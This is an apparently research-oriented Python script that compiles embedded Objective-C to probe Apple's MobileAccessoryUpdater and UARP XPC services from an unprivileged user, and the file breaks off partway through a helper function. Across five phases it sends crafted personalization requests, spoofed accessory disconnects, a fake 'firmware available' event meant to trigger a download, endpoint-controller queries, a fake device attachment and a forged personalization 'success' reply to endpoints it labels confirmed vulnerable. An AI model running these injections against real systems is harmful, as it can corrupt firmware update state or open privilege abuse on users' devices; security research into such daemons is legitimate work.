#!/usr/bin/env python3
"""
uarp_personalization_probe.py — UARP Personalization Injection Probe
=====================================================================
Version 1.0.0 — zero external dependencies

Prerequisite findings (from uarp_protocol_probe.py):
  - com.apple.accessoryupdater.observer  : ALL AUDaemonProtocol methods
    DELIVERED from uid=501, including personalizationRequest:
  - com.apple.MobileAccessoryUpdater     : Same — all 7 methods delivered
  - com.apple.MobileAccessoryUpdater.defaultClient : XPC_ERROR on
    queryDeviceList (dispatched, not hard-rejected)

This script goes deeper on those three surfaces:

  Phase 1  Structured personalizationRequest — send real NSDictionary
           payloads with known key names from string inventory, observe
           daemon response (crash, error, silent accept)

  Phase 2  accessoryDisconnected: with crafted accessory objects —
           test whether the observer endpoint routes disconnects into
           the state machine, producing observable side effects

  Phase 3  didFind:info:updateAvailable:needsDownload:error: injection —
           attempt to inject a firmware-available event with a crafted
           info dictionary, observe whether the daemon queues a download

  Phase 4  endpoint.control protocol probe — send UARPEndpointController
           methods to the coprocessor control plane endpoints that
           dropped on AUDaemonProtocol (they need their own interface)

  Phase 5  defaultClient AUServiceProtocol deep probe — wire the correct
           protocol and retry the methods that dropped in the prior run

Output
------
  ./logs/uarp_personalization_probe_<timestamp>.txt
  ./logs/uarp_personalization_probe_<timestamp>.json

Usage
-----
  python3 uarp_personalization_probe.py [--verbose] [--settle SECONDS]
                                        [--timeout SECONDS]

Requirements
------------
  clang (Xcode CLT), Python 3.6+
"""

from __future__ import annotations

import argparse
import json
import os
import subprocess
import sys
import tempfile
from dataclasses import dataclass, field, asdict
from datetime import datetime
from pathlib import Path
from typing import Optional

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

SCRIPT_VERSION = "1.0.0"
TIMESTAMP_FORMAT = "%Y%m%d_%H%M%S"
OUTPUT_DIR = Path.cwd() / "logs"

# Confirmed vulnerable endpoints
TARGET_OBSERVER   = "com.apple.accessoryupdater.observer"
TARGET_MAU        = "com.apple.MobileAccessoryUpdater"
TARGET_CLIENT     = "com.apple.MobileAccessoryUpdater.defaultClient"
TARGET_EP_CONTROL = "com.apple.uarp.endpoint.control"
TARGET_EP_XPORT   = "com.apple.uarp.endpoint.transport"

SETTLE_SECONDS  = 0.5
TIMEOUT_SECONDS = 3.0

# ---------------------------------------------------------------------------
# ObjC probe source
# ---------------------------------------------------------------------------

OBJC_SOURCE = r"""
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>
#import <dlfcn.h>

/* ── Output ── */
static void emit(const char *ep, const char *phase,
                 const char *test_id, const char *result,
                 double elapsed_ms, const char *detail) {
    printf("%s|%s|%s|%s|%.0f|%s\n",
           ep, phase, test_id, result, elapsed_ms, detail);
    fflush(stdout);
}

/* ── Timing globals ── */
static double g_settle_ms  = 500.0;
static double g_timeout_ms = 3000.0;

/* ── Connection state ── */
typedef struct {
    BOOL   invalidated;
    BOOL   interrupted;
    double elapsed_ms;
    dispatch_semaphore_t sem;
    NSDate *start;
} CS;

static void cs_reset(CS *cs) {
    cs->invalidated = NO;
    cs->interrupted = NO;
    cs->elapsed_ms  = 0.0;
    cs->sem         = dispatch_semaphore_create(0);
    cs->start       = [NSDate date];
}

static NSXPCConnection *open_conn(const char *svc_cstr, CS *cs,
                                   Protocol *proto) {
    NSString *svc = [NSString stringWithUTF8String:svc_cstr];
    NSXPCConnection *conn =
        [[NSXPCConnection alloc] initWithMachServiceName:svc options:0];
    if (!conn) return nil;
    cs_reset(cs);
    conn.invalidationHandler = ^{
        cs->elapsed_ms  = -[cs->start timeIntervalSinceNow] * 1000.0;
        cs->invalidated = YES;
        dispatch_semaphore_signal(cs->sem);
    };
    conn.interruptionHandler = ^{
        cs->elapsed_ms  = -[cs->start timeIntervalSinceNow] * 1000.0;
        cs->interrupted = YES;
        dispatch_semaphore_signal(cs->sem);
    };
    if (proto) {
        conn.remoteObjectInterface =
            [NSXPCInterface interfaceWithProtocol:proto];
    }
    [conn resume];
    return conn;
}

static BOOL wait_ms(CS *cs, double ms) {
    dispatch_time_t t = dispatch_time(DISPATCH_TIME_NOW,
                                      (int64_t)(ms * NSEC_PER_MSEC));
    return dispatch_semaphore_wait(cs->sem, t) != 0; /* YES = still alive */
}

static void close_conn(NSXPCConnection **conn) {
    if (*conn) { [*conn invalidate]; *conn = nil; }
    [NSThread sleepForTimeInterval:0.2];
}

/* ── Protocol definitions ── */

@protocol AUDaemonProbe <NSObject>
@required
- (void)progress:(double)p;
- (void)accessoryDisconnected:(id)acc;
- (void)log:(int)lvl format:(NSString *)fmt;
- (void)personalizationRequest:(id)req;
- (void)reportAnalytics:(id)a info:(id)i;
- (void)didApply:(BOOL)ok info:(id)i error:(id)e;
- (void)didBootstrap:(BOOL)ok info:(id)i error:(id)e;
- (void)didDownload:(BOOL)ok info:(id)i error:(id)e;
- (void)didFind:(BOOL)ok info:(id)i
  updateAvailable:(BOOL)avail needsDownload:(BOOL)needs error:(id)e;
- (void)didFinish:(BOOL)ok info:(id)i error:(id)e;
- (void)didPrepare:(BOOL)ok info:(id)i error:(id)e;
@optional
- (void)issueNotification:(id)n;
@end

@protocol AUServiceProbe <NSObject>
@required
- (void)queryDeviceList:(void(^)(id))reply;
- (void)personalizationResponse:(id)resp response:(id)r status:(id)s;
- (void)deviceClassAttached:(id)cls options:(id)opts withReply:(void(^)(id))reply;
- (void)findFirmwareWithOptions:(id)opts remote:(BOOL)remote;
- (void)applyFirmwareWithOptions:(id)opts;
- (void)downloadFirmwareWithOptions:(id)opts;
- (void)bootstrapWithOptions:(id)opts;
- (void)finishWithOptions:(id)opts;
- (void)prepareFirmwareWithOptions:(id)opts;
@end

/* UARPEndpointControllerProtocol — from runtime inventory */
@protocol UARPEndpointControllerProbe <NSObject>
@required
- (void)endpointControllerQueryNumberOfEndpoints:(id)ep reply:(void(^)(id))reply;
- (void)endpointControllerQueryFirmwareVersion:(id)ep reply:(void(^)(id))reply;
- (void)endpointControllerQueryStagedFirmwareVersion:(id)ep reply:(void(^)(id))reply;
- (void)endpointControllerQuerySerialNumber:(id)ep reply:(void(^)(id))reply;
- (void)endpointControllerQueryAppleModelNumber:(id)ep reply:(void(^)(id))reply;
- (void)endpointControllerQueryECID:(id)ep endpointNumber:(id)n componentNumber:(id)c reply:(void(^)(id))reply;
- (void)endpointControllerClearDatabase;
- (void)endpointControllerMonitorForDevices;
- (void)endpointControllerCheckAssetManager:(id)mgr;
@end

/* ════════════════════════════════════════════════════════
   PHASE 1 — Structured personalizationRequest payloads
   ════════════════════════════════════════════════════════ */

static void phase1_personalization(const char *svc) {
    Protocol *proto = NSProtocolFromString(@"AUDaemonProtocol")
                   ?: @protocol(AUDaemonProbe);

    /* Payloads ordered by information value */
    NSArray *payloads = @[
        /* 1a: empty dict — does daemon crash? does it log? */
        @{},

        /* 1b: known key names from string inventory */
        @{
            @"personalizationRequired": @YES,
            @"personalizationParameterDict": @{},
        },

        /* 1c: minimal personalization vector structure */
        @{
            @"personalizationRequired": @YES,
            @"personalizationRequestDict": @{
                @"personalizationOffset": @0,
                @"version": @0,
            },
            @"personalizationParameterDict": @{},
        },

        /* 1d: trigger baseband re-personalization path */
        @{
            @"personalizationRequired": @YES,
            @"bbParameters": @{},
            @"personalizationRequestDict": @{},
        },

        /* 1e: nil — baseline (already confirmed DELIVERED) */
        [NSNull null],
    ];

    NSArray *payloadNames = @[
        @"empty_dict",
        @"known_keys_basic",
        @"personalization_vector_stub",
        @"bbParameters_trigger",
        @"nil_baseline",
    ];

    for (NSUInteger pi = 0; pi < payloads.count; pi++) {
        CS cs;
        NSXPCConnection *conn = open_conn(svc, &cs, proto);
        if (!conn) {
            emit(svc, "P1_personalization",
                 [payloadNames[pi] UTF8String], "NO_SERVICE", 0, "");
            continue;
        }

        if (!wait_ms(&cs, g_settle_ms)) {
            emit(svc, "P1_personalization",
                 [payloadNames[pi] UTF8String],
                 cs.invalidated ? "AUTH_GATE" : "INTERRUPTED",
                 cs.elapsed_ms, "dropped before send");
            close_conn(&conn);
            continue;
        }

        cs_reset(&cs);
        NSDate *t0 = [NSDate date];
        id payload = payloads[pi];
        if ([payload isKindOfClass:[NSNull class]]) payload = nil;

        __block NSError *xpc_err = nil;
        @try {
            id<AUDaemonProbe> proxy =
                [conn remoteObjectProxyWithErrorHandler:^(NSError *e){
                    xpc_err = e;
                    dispatch_semaphore_signal(cs.sem);
                }];
            [proxy personalizationRequest:payload];
        } @catch (NSException *ex) {
            double el = -[t0 timeIntervalSinceNow] * 1000.0;
            emit(svc, "P1_personalization",
                 [payloadNames[pi] UTF8String], "EXCEPTION", el,
                 [[ex reason] UTF8String] ?: "?");
            close_conn(&conn);
            continue;
        }

        BOOL alive = wait_ms(&cs, g_settle_ms);
        double el  = -[t0 timeIntervalSinceNow] * 1000.0;

        if (!alive && cs.invalidated) {
            emit(svc, "P1_personalization",
                 [payloadNames[pi] UTF8String], "DROPPED_FAST",
                 cs.elapsed_ms, "invalidated after personalizationRequest");
        } else if (!alive && cs.interrupted) {
            emit(svc, "P1_personalization",
                 [payloadNames[pi] UTF8String], "DROPPED_FAST",
                 cs.elapsed_ms, "interrupted after personalizationRequest");
        } else if (xpc_err) {
            emit(svc, "P1_personalization",
                 [payloadNames[pi] UTF8String], "XPC_ERROR", el,
                 [[xpc_err localizedDescription] UTF8String] ?: "?");
        } else {
            NSString *detail = [NSString stringWithFormat:
                @"payload=%@", [payloads[pi] description]];
            emit(svc, "P1_personalization",
                 [payloadNames[pi] UTF8String], "DELIVERED", el,
                 [detail UTF8String]);
        }

        close_conn(&conn);
    }
}

/* ════════════════════════════════════════════════════════
   PHASE 2 — accessoryDisconnected: with crafted objects
   ════════════════════════════════════════════════════════ */

static void phase2_accessory_disconnect(const char *svc) {
    Protocol *proto = NSProtocolFromString(@"AUDaemonProtocol")
                   ?: @protocol(AUDaemonProbe);

    /* Crafted accessory objects — dicts mimicking AUDAccessory properties */
    NSArray *accs = @[
        /* 2a: empty dict */
        @{},
        /* 2b: accessory with identifiers that match known string patterns */
        @{
            @"productGroup": @"com.apple.accessory.test",
            @"productNumber": @"A9999",
            @"deviceClass": @"TestDevice",
        },
        /* 2c: accessory mimicking Apple Pencil product group */
        @{
            @"productGroup": @"com.apple.accessory.pencil",
            @"deviceClass": @"Pencil",
            @"hardwareVersion": @"1.0",
            @"firmwareVersion": @"1.0.0",
        },
        /* 2d: nil */
        [NSNull null],
    ];

    NSArray *accNames = @[
        @"empty_dict",
        @"generic_accessory",
        @"pencil_accessory",
        @"nil",
    ];

    for (NSUInteger i = 0; i < accs.count; i++) {
        CS cs;
        NSXPCConnection *conn = open_conn(svc, &cs, proto);
        if (!conn) {
            emit(svc, "P2_disconnect",
                 [accNames[i] UTF8String], "NO_SERVICE", 0, "");
            continue;
        }
        if (!wait_ms(&cs, g_settle_ms)) {
            emit(svc, "P2_disconnect",
                 [accNames[i] UTF8String],
                 cs.invalidated ? "AUTH_GATE" : "INTERRUPTED",
                 cs.elapsed_ms, "dropped before send");
            close_conn(&conn);
            continue;
        }

        cs_reset(&cs);
        NSDate *t0 = [NSDate date];
        id acc = accs[i];
        if ([acc isKindOfClass:[NSNull class]]) acc = nil;

        __block NSError *xpc_err = nil;
        @try {
            id<AUDaemonProbe> proxy =
                [conn remoteObjectProxyWithErrorHandler:^(NSError *e){
                    xpc_err = e;
                    dispatch_semaphore_signal(cs.sem);
                }];
            [proxy accessoryDisconnected:acc];
        } @catch (NSException *ex) {
            double el = -[t0 timeIntervalSinceNow] * 1000.0;
            emit(svc, "P2_disconnect", [accNames[i] UTF8String],
                 "EXCEPTION", el, [[ex reason] UTF8String] ?: "?");
            close_conn(&conn);
            continue;
        }

        BOOL alive = wait_ms(&cs, g_settle_ms);
        double el  = -[t0 timeIntervalSinceNow] * 1000.0;

        const char *result =
            (!alive && cs.invalidated) ? "DROPPED_FAST" :
            (!alive && cs.interrupted) ? "DROPPED_FAST" :
            xpc_err ? "XPC_ERROR" : "DELIVERED";

        NSString *detail = xpc_err ?
            [xpc_err localizedDescription] :
            [NSString stringWithFormat:@"acc=%@", [accs[i] description]];

        emit(svc, "P2_disconnect", [accNames[i] UTF8String],
             result, el, [detail UTF8String]);
        close_conn(&conn);
    }
}

/* ════════════════════════════════════════════════════════
   PHASE 3 — didFind: firmware injection
   Goal: inject a fake firmware-available event and see if
   the daemon queues a download or emits a notification
   ════════════════════════════════════════════════════════ */

static void phase3_firmware_inject(const char *svc) {
    Protocol *proto = NSProtocolFromString(@"AUDaemonProtocol")
                   ?: @protocol(AUDaemonProbe);

    typedef struct { BOOL ok; id info; BOOL avail; BOOL needs; id err; }
        FindArgs;

    /* Test cases: vary updateAvailable and needsDownload flags */
    FindArgs cases[] = {
        /* 3a: safe baseline — no update available */
        { NO, nil, NO, NO, nil },
        /* 3b: update available, no download needed */
        { YES, nil, YES, NO, nil },
        /* 3c: update available, download needed — trigger download queue? */
        { YES, nil, YES, YES, nil },
        /* 3d: with crafted info dict */
        { YES,
          @{ @"productGroup": @"com.apple.accessory.pencil",
             @"assetID": @"test-asset-001",
             @"firmwareVersion": @"99.0.0" },
          YES, YES, nil },
        /* 3e: error case — what does daemon do with a non-nil error? */
        { NO,
          nil,
          NO, NO,
          [NSError errorWithDomain:@"UARPTestError" code:1
                    userInfo:@{NSLocalizedDescriptionKey: @"injected"}] },
    };
    const char *case_names[] = {
        "no_update",
        "update_no_download",
        "update_needs_download",
        "crafted_info_dict",
        "error_injection",
    };
    int n_cases = 5;

    for (int i = 0; i < n_cases; i++) {
        CS cs;
        NSXPCConnection *conn = open_conn(svc, &cs, proto);
        if (!conn) {
            emit(svc, "P3_fw_inject", case_names[i], "NO_SERVICE", 0, "");
            continue;
        }
        if (!wait_ms(&cs, g_settle_ms)) {
            emit(svc, "P3_fw_inject", case_names[i],
                 cs.invalidated ? "AUTH_GATE" : "INTERRUPTED",
                 cs.elapsed_ms, "dropped before send");
            close_conn(&conn);
            continue;
        }

        cs_reset(&cs);
        NSDate *t0 = [NSDate date];
        __block NSError *xpc_err = nil;
        FindArgs a = cases[i];

        @try {
            id<AUDaemonProbe> proxy =
                [conn remoteObjectProxyWithErrorHandler:^(NSError *e){
                    xpc_err = e;
                    dispatch_semaphore_signal(cs.sem);
                }];
            [proxy didFind:a.ok info:a.info
           updateAvailable:a.avail needsDownload:a.needs error:a.err];
        } @catch (NSException *ex) {
            double el = -[t0 timeIntervalSinceNow] * 1000.0;
            emit(svc, "P3_fw_inject", case_names[i], "EXCEPTION", el,
                 [[ex reason] UTF8String] ?: "?");
            close_conn(&conn);
            continue;
        }

        BOOL alive = wait_ms(&cs, g_settle_ms);
        double el  = -[t0 timeIntervalSinceNow] * 1000.0;

        const char *result =
            (!alive && cs.invalidated) ? "DROPPED_FAST" :
            (!alive && cs.interrupted) ? "DROPPED_FAST" :
            xpc_err ? "XPC_ERROR" : "DELIVERED";

        NSString *detail;
        if (xpc_err)
            detail = [xpc_err localizedDescription];
        else
            detail = [NSString stringWithFormat:
                @"ok=%d avail=%d needs=%d info=%@",
                a.ok, a.avail, a.needs, a.info ?: @"nil"];

        emit(svc, "P3_fw_inject", case_names[i], result, el,
             [detail UTF8String]);
        close_conn(&conn);
    }
}

/* ════════════════════════════════════════════════════════
   PHASE 4 — endpoint.control with correct protocol
   ════════════════════════════════════════════════════════ */

static void phase4_endpoint_control(const char *svc) {
    /* Try runtime protocol first, fall back to local */
    Protocol *proto =
        NSProtocolFromString(@"UARPEndpointControllerProtocol")
     ?: @protocol(UARPEndpointControllerProbe);

    CS cs;
    NSXPCConnection *conn = open_conn(svc, &cs, proto);
    if (!conn) {
        emit(svc, "P4_ep_ctrl", "connect", "NO_SERVICE", 0, "");
        return;
    }

    if (!wait_ms(&cs, g_settle_ms)) {
        emit(svc, "P4_ep_ctrl", "connect",
             cs.invalidated ? "AUTH_GATE" : "INTERRUPTED",
             cs.elapsed_ms, "dropped on connect");
        close_conn(&conn);
        return;
    }
    emit(svc, "P4_ep_ctrl", "connect", "OPEN",
         -[cs.start timeIntervalSinceNow] * 1000.0,
         "alive with UARPEndpointControllerProtocol interface");

    /* Test 4a: queryNumberOfEndpoints — safest read query */
    cs_reset(&cs);
    NSDate *t0 = [NSDate date];
    __block id   ep_count_result = nil;
    __block NSError *xpc_err = nil;

    @try {
        id<UARPEndpointControllerProbe> proxy =
            [conn remoteObjectProxyWithErrorHandler:^(NSError *e){
                xpc_err = e;
                dispatch_semaphore_signal(cs.sem);
            }];
        [proxy endpointControllerQueryNumberOfEndpoints:nil
               reply:^(id r){
                    ep_count_result = r;
                    dispatch_semaphore_signal(cs.sem);
               }];
    } @catch (NSException *ex) {
        emit(svc, "P4_ep_ctrl", "queryNumberOfEndpoints", "EXCEPTION",
             -[t0 timeIntervalSinceNow] * 1000.0,
             [[ex reason] UTF8String] ?: "?");
        close_conn(&conn);
        return;
    }

    {
        dispatch_time_t dl = dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(g_timeout_ms * NSEC_PER_MSEC));
        long fired = dispatch_semaphore_wait(cs.sem, dl);
        double el  = -[t0 timeIntervalSinceNow] * 1000.0;

        if (!fired) {
            if (cs.invalidated || cs.interrupted) {
                emit(svc, "P4_ep_ctrl", "queryNumberOfEndpoints",
                     "DROPPED_FAST", cs.elapsed_ms, "dropped awaiting reply");
                close_conn(&conn);
                return;
            } else if (xpc_err) {
                emit(svc, "P4_ep_ctrl", "queryNumberOfEndpoints",
                     "XPC_ERROR", el,
                     [[xpc_err localizedDescription] UTF8String] ?: "?");
            } else {
                NSString *detail = ep_count_result ?
                    [NSString stringWithFormat:@"REPLY: %@", ep_count_result] :
                    @"reply block called with nil";
                emit(svc, "P4_ep_ctrl", "queryNumberOfEndpoints",
                     "REPLY_RECEIVED", el, [detail UTF8String]);
            }
        } else {
            emit(svc, "P4_ep_ctrl", "queryNumberOfEndpoints",
                 "TIMEOUT_ALIVE", el, "no reply within timeout");
        }
    }

    /* Test 4b: monitorForDevices — trigger device scan */
    cs_reset(&cs);
    t0 = [NSDate date]; xpc_err = nil;
    @try {
        id<UARPEndpointControllerProbe> proxy =
            [conn remoteObjectProxyWithErrorHandler:^(NSError *e){
                xpc_err = e;
                dispatch_semaphore_signal(cs.sem);
            }];
        [proxy endpointControllerMonitorForDevices];
    } @catch (NSException *ex) {
        emit(svc, "P4_ep_ctrl", "monitorForDevices", "EXCEPTION",
             -[t0 timeIntervalSinceNow] * 1000.0,
             [[ex reason] UTF8String] ?: "?");
        close_conn(&conn);
        return;
    }
    BOOL alive = wait_ms(&cs, g_settle_ms);
    double el  = -[t0 timeIntervalSinceNow] * 1000.0;
    const char *r4b =
        (!alive && cs.invalidated) ? "DROPPED_FAST" :
        (!alive && cs.interrupted) ? "DROPPED_FAST" :
        xpc_err ? "XPC_ERROR" : "DELIVERED";
    NSString *d4b = xpc_err ? [xpc_err localizedDescription]
                             : @"monitorForDevices sent";
    emit(svc, "P4_ep_ctrl", "monitorForDevices", r4b, el, [d4b UTF8String]);

    /* Test 4c: queryFirmwareVersion for endpoint 0 */
    if (strcmp(r4b, "DROPPED_FAST") != 0) {
        cs_reset(&cs);
        t0 = [NSDate date]; xpc_err = nil;
        __block id fw_result = nil;
        @try {
            id<UARPEndpointControllerProbe> proxy =
                [conn remoteObjectProxyWithErrorHandler:^(NSError *e){
                    xpc_err = e;
                    dispatch_semaphore_signal(cs.sem);
                }];
            [proxy endpointControllerQueryFirmwareVersion:@"endpoint-0"
                   reply:^(id r){
                        fw_result = r;
                        dispatch_semaphore_signal(cs.sem);
                   }];
        } @catch (NSException *ex) {
            emit(svc, "P4_ep_ctrl", "queryFirmwareVersion", "EXCEPTION",
                 -[t0 timeIntervalSinceNow] * 1000.0,
                 [[ex reason] UTF8String] ?: "?");
            close_conn(&conn);
            return;
        }
        dispatch_time_t dl = dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(g_timeout_ms * NSEC_PER_MSEC));
        long fired2 = dispatch_semaphore_wait(cs.sem, dl);
        el = -[t0 timeIntervalSinceNow] * 1000.0;
        if (!fired2) {
            const char *r4c =
                (cs.invalidated || cs.interrupted) ? "DROPPED_FAST" :
                xpc_err ? "XPC_ERROR" : "REPLY_RECEIVED";
            NSString *d4c = xpc_err ? [xpc_err localizedDescription] :
                fw_result ?
                [NSString stringWithFormat:@"FW_VERSION: %@", fw_result] :
                @"nil reply";
            emit(svc, "P4_ep_ctrl", "queryFirmwareVersion", r4c, el,
                 [d4c UTF8String]);
        } else {
            emit(svc, "P4_ep_ctrl", "queryFirmwareVersion",
                 "TIMEOUT_ALIVE", el, "no reply");
        }
    }

    close_conn(&conn);
}

/* ════════════════════════════════════════════════════════
   PHASE 5 — defaultClient with AUServiceProtocol (correct protocol)
   ════════════════════════════════════════════════════════ */

static void phase5_default_client_service(const char *svc) {
    Protocol *proto =
        NSProtocolFromString(@"AUServiceProtocol")
     ?: @protocol(AUServiceProbe);

    CS cs;
    NSXPCConnection *conn = open_conn(svc, &cs, proto);
    if (!conn) {
        emit(svc, "P5_client_svc", "connect", "NO_SERVICE", 0, "");
        return;
    }
    if (!wait_ms(&cs, g_settle_ms)) {
        emit(svc, "P5_client_svc", "connect",
             cs.invalidated ? "AUTH_GATE" : "INTERRUPTED",
             cs.elapsed_ms, "dropped on connect");
        close_conn(&conn);
        return;
    }
    emit(svc, "P5_client_svc", "connect", "OPEN",
         -[cs.start timeIntervalSinceNow] * 1000.0,
         "alive with AUServiceProtocol interface");

    /* 5a: queryDeviceList */
    cs_reset(&cs);
    NSDate *t0 = [NSDate date];
    __block id device_list = nil;
    __block NSError *xpc_err = nil;
    @try {
        id<AUServiceProbe> proxy =
            [conn remoteObjectProxyWithErrorHandler:^(NSError *e){
                xpc_err = e;
                dispatch_semaphore_signal(cs.sem);
            }];
        [proxy queryDeviceList:^(id list){
            device_list = list;
            dispatch_semaphore_signal(cs.sem);
        }];
    } @catch (NSException *ex) {
        emit(svc, "P5_client_svc", "queryDeviceList", "EXCEPTION",
             -[t0 timeIntervalSinceNow] * 1000.0,
             [[ex reason] UTF8String] ?: "?");
        close_conn(&conn);
        return;
    }
    {
        dispatch_time_t dl = dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(g_timeout_ms * NSEC_PER_MSEC));
        long fired = dispatch_semaphore_wait(cs.sem, dl);
        double el  = -[t0 timeIntervalSinceNow] * 1000.0;
        if (!fired) {
            if (cs.invalidated || cs.interrupted) {
                emit(svc, "P5_client_svc", "queryDeviceList", "DROPPED_FAST",
                     cs.elapsed_ms, "dropped awaiting reply");
                close_conn(&conn);
                return;
            } else if (xpc_err) {
                emit(svc, "P5_client_svc", "queryDeviceList", "XPC_ERROR", el,
                     [[xpc_err localizedDescription] UTF8String] ?: "?");
            } else {
                NSString *d = device_list ?
                    [NSString stringWithFormat:@"DEVICE_LIST: %@", device_list] :
                    @"reply_nil - empty device list";
                emit(svc, "P5_client_svc", "queryDeviceList",
                     "REPLY_RECEIVED", el, [d UTF8String]);
            }
        } else {
            emit(svc, "P5_client_svc", "queryDeviceList",
                 "TIMEOUT_ALIVE", el, "no reply");
        }
    }

    /* 5b: deviceClassAttached — attach a fake device class */
    cs_reset(&cs);
    t0 = [NSDate date]; xpc_err = nil;
    __block id attach_reply = nil;
    @try {
        id<AUServiceProbe> proxy =
            [conn remoteObjectProxyWithErrorHandler:^(NSError *e){
                xpc_err = e;
                dispatch_semaphore_signal(cs.sem);
            }];
        [proxy deviceClassAttached:@"TestDevice"
                           options:@{}
                         withReply:^(id r){
                             attach_reply = r;
                             dispatch_semaphore_signal(cs.sem);
                         }];
    } @catch (NSException *ex) {
        emit(svc, "P5_client_svc", "deviceClassAttached", "EXCEPTION",
             -[t0 timeIntervalSinceNow] * 1000.0,
             [[ex reason] UTF8String] ?: "?");
        close_conn(&conn);
        return;
    }
    {
        dispatch_time_t dl = dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(g_timeout_ms * NSEC_PER_MSEC));
        long fired = dispatch_semaphore_wait(cs.sem, dl);
        double el  = -[t0 timeIntervalSinceNow] * 1000.0;
        if (!fired) {
            const char *r5b =
                (cs.invalidated || cs.interrupted) ? "DROPPED_FAST" :
                xpc_err ? "XPC_ERROR" : "REPLY_RECEIVED";
            NSString *d5b = xpc_err ? [xpc_err localizedDescription] :
                attach_reply ?
                [NSString stringWithFormat:@"REPLY: %@", attach_reply] :
                @"reply_nil";
            emit(svc, "P5_client_svc", "deviceClassAttached", r5b, el,
                 [d5b UTF8String]);
        } else {
            emit(svc, "P5_client_svc", "deviceClassAttached",
                 "TIMEOUT_ALIVE", el, "no reply - may be queued");
        }
    }

    /* 5c: personalizationResponse injection */
    cs_reset(&cs);
    t0 = [NSDate date]; xpc_err = nil;
    @try {
        id<AUServiceProbe> proxy =
            [conn remoteObjectProxyWithErrorHandler:^(NSError *e){
                xpc_err = e;
                dispatch_semaphore_signal(cs.sem);
            }];
        [proxy personalizationResponse:@{}
                              response:@{}
                                status:@"success"];
    } @catch (NSException *ex) {
        emit(svc, "P5_client_svc", "personalizationResponse", "EXCEPTION",
             -[t0 timeIntervalSinceNow] * 1000.0,
             [[ex reason] UTF8String] ?: "?");
        close_conn(&conn);
        return;
    }
    BOOL alive5c = wait_ms(&cs, g_settle_ms);
    double el5c  = -[t0 timeIntervalSinceNow] * 1000.0;
    const char *r5c =
        (!alive5c && cs.invalidated) ? "DROPPED_FAST" :
        (!alive5c && cs.interrupted) ? "DROPPED_FAST" :
        xpc_err ? "XPC_ERROR" : "DELIVERED";
    NSString *d5c = xpc_err ? [xpc_err localizedDescription]
                             : @"personalizationResponse:{} sent";
    emit(svc, "P5_client_svc", "personalizationResponse", r5c, el5c,
         [d5c UTF8String]);

    close_conn(&conn);
}

/* ════════════════════════════════════════════════════════
   main
   argv: <settle_ms> <timeout_ms>
         <observer_svc> <mau_svc> <client_svc>
         <ep_control_svc> <ep_transport_svc>
   ════════════════════════════════════════════════════════ */
int main(int argc, const char *argv[]) {
    @autoreleasepool {
        if (argc < 8) {
            fprintf(stderr,
                "Usage: %s <settle_ms> <timeout_ms>"
                " <observer> <mau> <client>"
                " <ep_control> <ep_transport>\n", argv[0]);
            return 1;
        }

        g_settle_ms  = atof(argv[1]);
        g_timeout_ms = atof(argv[2]);
        const char *svc_observer   = argv[3];
        const char *svc_mau        = argv[4];
        const char *svc_client     = argv[5];
        const char *svc_ep_ctrl    = argv[6];
        const char *svc_ep_xport   = argv[7];

        /* Load framework */
        const char *fw =
            "/System/Library/PrivateFrameworks/"
            "MobileAccessoryUpdater.framework/"
            "MobileAccessoryUpdater";
        void *h = dlopen(fw, RTLD_NOW | RTLD_GLOBAL);
        fprintf(stderr, "[fw] %s\n", h ? "loaded" : dlerror());

        /* Phase 1: personalization on observer and MAU */
        fprintf(stderr, "\n[Phase 1] personalizationRequest structured payloads\n");
        phase1_personalization(svc_observer);
        printf("---PHASE_SEP---\n");
        phase1_personalization(svc_mau);
        printf("---PHASE_SEP---\n");

        /* Phase 2: accessoryDisconnected crafted objects */
        fprintf(stderr, "\n[Phase 2] accessoryDisconnected crafted objects\n");
        phase2_accessory_disconnect(svc_observer);
        printf("---PHASE_SEP---\n");
        phase2_accessory_disconnect(svc_mau);
        printf("---PHASE_SEP---\n");

        /* Phase 3: firmware inject */
        fprintf(stderr, "\n[Phase 3] didFind firmware injection\n");
        phase3_firmware_inject(svc_observer);
        printf("---PHASE_SEP---\n");
        phase3_firmware_inject(svc_mau);
        printf("---PHASE_SEP---\n");

        /* Phase 4: endpoint.control with correct protocol */
        fprintf(stderr, "\n[Phase 4] endpoint.control protocol probe\n");
        phase4_endpoint_control(svc_ep_ctrl);
        printf("---PHASE_SEP---\n");
        phase4_endpoint_control(svc_ep_xport);
        printf("---PHASE_SEP---\n");

        /* Phase 5: defaultClient with AUServiceProtocol */
        fprintf(stderr, "\n[Phase 5] defaultClient AUServiceProtocol\n");
        phase5_default_client_service(svc_client);
        printf("---PHASE_SEP---\n");
    }
    return 0;
}
"""

# ---------------------------------------------------------------------------
# Data model
# ---------------------------------------------------------------------------

@dataclass
class ProbeResult:
    service: str
    phase: str
    test_id: str
    result: str = "UNKNOWN"
    elapsed_ms: float = 0.0
    detail: str = ""


@dataclass
class ProbeReport:
    script_version: str = SCRIPT_VERSION
    timestamp: str = ""
    hostname: str = ""
    os_version: str = ""
    hw_model: str = ""
    uid: int = 0
    euid: int = 0
    results: list[ProbeResult] = field(default_factory=list)
    summary: dict = field(default_factory=dict)


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def run(args: list[str], timeout: float = 60.0,
        input_text: Optional[str] = None) -> tuple[int, str, str]:
    try:
        r = subprocess.run(
            args, capture_output=True, text=True,
            timeout=timeout, input=input_text,
        )
        return r.returncode, r.stdout, r.stderr
    except subprocess.TimeoutExpired:
        return -1, "", f"timeout after {timeout}s"
    except FileNotFoundError:
        return -1, "", f"not found: {args[0]}"
    except Exception as e:
        return -1, "", str(e)


def banner(text: str) -> str:
    line = "=" * 70
    return f"\n{line}\n  {text}\n{line}"


def log(msg: str, v: bool = False, verbose: bool = False) -> None:
    if v and not verbose:
        return
    ts = datetime.now().strftime("%H:%M:%S.%f")[:-3]
    print(f"[{ts}] {msg}")


def compile_helper(src: str, out_path: str) -> tuple[bool, str]:
    with tempfile.NamedTemporaryFile(suffix=".m", mode="w", delete=False) as f:
        f.write(src)
        src_path = f.name
    rc, _, stderr = run(
        ["clang", "-fobjc-arc", "-framework", "Foundation",
         "-O0", "-o", out_path, src_path],
        timeout=30.0,
    )
    os.unlink(src_path)
    return (rc == 0), stderr.strip()


def sysinfo() -> dict[str, str]:
    info: dict[str, str] = {}
    for cmd, key in [
